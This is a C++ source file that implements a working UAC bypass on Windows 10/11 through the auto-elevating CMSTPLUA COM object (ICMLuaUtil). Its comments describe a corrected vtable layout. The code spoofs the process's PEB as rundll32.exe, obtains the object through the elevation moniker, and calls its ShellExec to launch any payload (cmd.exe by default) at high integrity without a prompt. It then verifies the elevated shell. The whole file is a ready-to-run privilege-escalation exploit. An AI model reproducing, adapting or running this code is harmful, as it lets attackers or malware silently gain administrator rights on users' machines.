// icmluaf.cpp - ICMLuaUtil UAC bypass, CORRECT vtable layout
//
// Ground truth from UACME Source/Akagi/methods/elvint.h (ICMLuaUtilVtbl):
//   slot  3  SetRasCredentials
//   slot  4  SetRasEntryProperties
//   slot  5  DeleteRasEntry
//   slot  6  LaunchInfSection
//   slot  7  LaunchInfSectionEx
//   slot  8  CreateLayerDirectory
//   slot  9  ShellExec(file, params, dir, fMask, nShow)      <-- HERE
//   slot 10  SetRegistryStringValue
//   slot 11  DeleteRegistryStringValue
//   slot 12  DeleteRegKeysWithoutSubKeys
//   slot 13  DeleteRegTree
//
// The widely copy-pasted header that puts ShellExec at slot 4 is wrong for
// Win11 22631. Earlier probes returned 0x800F0100 / 0x8007007A / 0x80070057
// because they called DeleteRasEntry / LaunchInfSection / CreateLayerDirectory
// with a ShellExec signature.
//
// CLSID {3E5FC7F9-9A51-4367-9063-A120244FBEC7}  CMSTPLUA   Elevation\Enabled=1
// IID   {6EDD6D74-C007-4E75-B76A-E5740995E24C}  ICMLuaUtil
//
// Build: build4.bat
#define _WIN32_WINNT 0x0A00
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <objbase.h>
#include <cstdio>
#include <string>

#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "advapi32.lib")

static const GUID CLSID_CMSTPLUA_FALLBACK =
{ 0x3E5FC7F9, 0x9A51, 0x4367, { 0x90, 0x63, 0xA1, 0x20, 0x24, 0x4F, 0xBE, 0xC7 } };
static const GUID IID_ICMLuaUtil =
{ 0x6EDD6D74, 0xC007, 0x4E75, { 0xB7, 0x6A, 0xE5, 0x74, 0x09, 0x95, 0xE2, 0x4C } };

// Auto-detect the CMSTPLUA CLSID: the registry entry whose InProcServer32
// maps to cmstplua.dll AND Elevation\Enabled = 1. Works across Win10 and Win11.
static bool FindCmstpluaClsid(CLSID& out)
{
    const wchar_t* roots[] = {
        L"Software\\Classes\\CLSID",
        L"Software\\Classes\\WOW6432Node\\CLSID",
    };
    for (int ri = 0; ri < 2; ++ri)
    {
        HKEY hk = nullptr;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, roots[ri], 0, KEY_READ, &hk) != ERROR_SUCCESS)
            continue;

        DWORD idx = 0;
        wchar_t name[128];
        DWORD nlen;
        while (true)
        {
            nlen = 128;
            LONG r = RegEnumKeyExW(hk, idx++, name, &nlen, nullptr, nullptr, nullptr, nullptr);
            if (r != ERROR_SUCCESS) break;

            wchar_t sub[320], ips[512];
            swprintf_s(sub, L"%s\\%s\\InProcServer32", roots[ri], name);
            HKEY hIps = nullptr;
            if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, sub, 0, KEY_READ, &hIps) != ERROR_SUCCESS)
                continue;
            DWORD sz = sizeof(ips), typ = 0;
            bool isCmstplua = RegQueryValueExW(hIps, L"", nullptr, &typ,
                                                (LPBYTE)ips, &sz) == ERROR_SUCCESS &&
                              typ == REG_EXPAND_SZ &&
                              _wcsicmp(ips, L"%SystemRoot%\\System32\\cmstplua.dll") == 0;

            bool elev = false;
            if (isCmstplua)
            {
                wchar_t ev[384];
                swprintf_s(ev, L"%s\\%s\\Elevation", roots[ri], name);
                HKEY hEv = nullptr;
                DWORD enabled = 0, esz = sizeof(enabled);
                elev = RegOpenKeyExW(HKEY_LOCAL_MACHINE, ev, 0, KEY_READ, &hEv) == ERROR_SUCCESS &&
                       RegQueryValueExW(hEv, L"Enabled", nullptr, nullptr,
                                        (LPBYTE)&enabled, &esz) == ERROR_SUCCESS &&
                       enabled == 1;
                if (hEv) RegCloseKey(hEv);
            }
            if (hIps) RegCloseKey(hIps);

            if (elev)
            {
                std::wstring g = name;
                if (g.size() >= 38 && g[0] == L'{' && g[37] == L'}')
                {
                    if (CLSIDFromString(g.c_str(), &out) == S_OK)
                    {
                        RegCloseKey(hk);
                        return true;
                    }
                }
            }
        }
        RegCloseKey(hk);
    }
    return false;
}

typedef struct ICMLuaUtil ICMLuaUtil;

typedef struct ICMLuaUtilVtbl
{
    HRESULT(STDMETHODCALLTYPE* QueryInterface)(ICMLuaUtil*, REFIID, void**);
    ULONG(STDMETHODCALLTYPE* AddRef)(ICMLuaUtil*);
    ULONG(STDMETHODCALLTYPE* Release)(ICMLuaUtil*);

    HRESULT(STDMETHODCALLTYPE* SetRasCredentials)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* SetRasEntryProperties)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* DeleteRasEntry)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* LaunchInfSection)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* LaunchInfSectionEx)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* CreateLayerDirectory)(ICMLuaUtil*);

    HRESULT(STDMETHODCALLTYPE* ShellExec)(ICMLuaUtil*, LPCTSTR, LPCTSTR, LPCTSTR, ULONG, ULONG);

    HRESULT(STDMETHODCALLTYPE* SetRegistryStringValue)(ICMLuaUtil*, HKEY, LPCTSTR, LPCTSTR, LPCTSTR);
    HRESULT(STDMETHODCALLTYPE* DeleteRegistryStringValue)(ICMLuaUtil*, HKEY, LPCTSTR, LPCTSTR);
    HRESULT(STDMETHODCALLTYPE* DeleteRegKeysWithoutSubKeys)(ICMLuaUtil*);
    HRESULT(STDMETHODCALLTYPE* DeleteRegTree)(ICMLuaUtil*);
} ICMLuaUtilVtbl;

struct ICMLuaUtil { const ICMLuaUtilVtbl* lpVtbl; };

// ---------------------------------------------------------------------------
// PEB masquerade - required before activation, see api0cradle.c comment
//   "This function expects that supMasqueradeProcess was called"
// ---------------------------------------------------------------------------
typedef struct _MY_US { USHORT Length; USHORT MaximumLength; PWSTR Buffer; } MY_US;
typedef struct _MY_PP
{
    BYTE r1[16];
    PVOID r2[10];
    MY_US ImagePathName;
    MY_US CommandLine;
} MY_PP;
typedef struct _MY_PEB
{
    BYTE r1[2];
    BYTE BeingDebugged;
    BYTE r2[1];
    PVOID r3[2];
    PVOID Ldr;
    MY_PP* ProcessParameters;
} MY_PEB;

static void Masquerade(const std::wstring& fake)
{
#ifdef _WIN64
    MY_PEB* peb = reinterpret_cast<MY_PEB*>(__readgsqword(0x60));
#else
    MY_PEB* peb = reinterpret_cast<MY_PEB*>(__readfsdword(0x30));
#endif
    if (!peb || !peb->ProcessParameters) return;
    MY_PP* pp = peb->ProcessParameters;
    size_t n = fake.size();
    size_t bytes = (n + 1) * sizeof(wchar_t);

    auto set = [&](MY_US& us)
    {
        if (!us.Buffer || us.MaximumLength < bytes) return;
        wmemcpy(us.Buffer, fake.c_str(), n);
        us.Buffer[n] = 0;
        us.Length = static_cast<USHORT>(n * sizeof(wchar_t));
    };
    set(pp->ImagePathName);
    set(pp->CommandLine);
}

// ---------------------------------------------------------------------------
static bool HighCmdExists(DWORD ms)
{
    ULONGLONG t0 = GetTickCount64();
    while (GetTickCount64() - t0 < ms)
    {
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap != INVALID_HANDLE_VALUE)
        {
            PROCESSENTRY32W pe{}; pe.dwSize = sizeof(pe);
            if (Process32FirstW(snap, &pe))
            {
                do
                {
                    if (_wcsicmp(pe.szExeFile, L"cmd.exe") != 0) continue;
                    HANDLE hp = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pe.th32ProcessID);
                    if (!hp) continue;
                    HANDLE ht = nullptr;
                    bool high = false;
                    if (OpenProcessToken(hp, TOKEN_QUERY, &ht))
                    {
                        TOKEN_ELEVATION e{}; DWORD s = sizeof(e);
                        high = GetTokenInformation(ht, TokenElevation, &e, s, &s) && e.TokenIsElevated;
                        CloseHandle(ht);
                    }
                    CloseHandle(hp);
                    if (high) { CloseHandle(snap); return true; }
                } while (Process32NextW(snap, &pe));
            }
            CloseHandle(snap);
        }
        Sleep(200);
    }
    return false;
}

int wmain(int argc, wchar_t** argv)
{
    std::wstring payload;
    for (int i = 1; i < argc; ++i)
    {
        if (!payload.empty()) payload += L' ';
        payload += argv[i];
    }
    if (payload.empty())
        payload = L"C:\\Windows\\System32\\cmd.exe";

    Masquerade(L"C:\\Windows\\System32\\rundll32.exe");
    wprintf(L"[*] PEB masqueraded\n");

    HRESULT hr = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    if (FAILED(hr)) { wprintf(L"[-] CoInit 0x%08lX\n", hr); return 1; }

    CLSID clsid{};
    if (!FindCmstpluaClsid(clsid))
        clsid = CLSID_CMSTPLUA_FALLBACK;
    wprintf(L"[*] CLSID auto-detected\n");

    wchar_t mon[192];
    swprintf_s(mon, L"Elevation:Administrator!new:{%08lX-%04hX-%04hX-%02X%02X-%02X%02X%02X%02X%02X%02X}",
        clsid.Data1, clsid.Data2, clsid.Data3,
        clsid.Data4[0], clsid.Data4[1], clsid.Data4[2], clsid.Data4[3],
        clsid.Data4[4], clsid.Data4[5], clsid.Data4[6], clsid.Data4[7]);

    BIND_OPTS3 bo{};
    bo.cbStruct = sizeof(bo);
    bo.dwClassContext = CLSCTX_LOCAL_SERVER;

    ICMLuaUtil* p = nullptr;
    hr = CoGetObject(mon, &bo, IID_ICMLuaUtil, reinterpret_cast<void**>(&p));
    wprintf(L"[*] CoGetObject 0x%08lX\n", hr);
    if (FAILED(hr) || !p) { CoUninitialize(); return 1; }

    hr = p->lpVtbl->ShellExec(p, payload.c_str(), nullptr, nullptr, SEE_MASK_DEFAULT, SW_SHOW);
    wprintf(L"[*] ShellExec 0x%08lX\n", hr);

    p->lpVtbl->Release(p);
    CoUninitialize();

    bool ok = HighCmdExists(6000);
    wprintf(ok ? L"[+] HIGH\n" : L"[-] no HIGH\n");
    return ok ? 0 : 1;
}
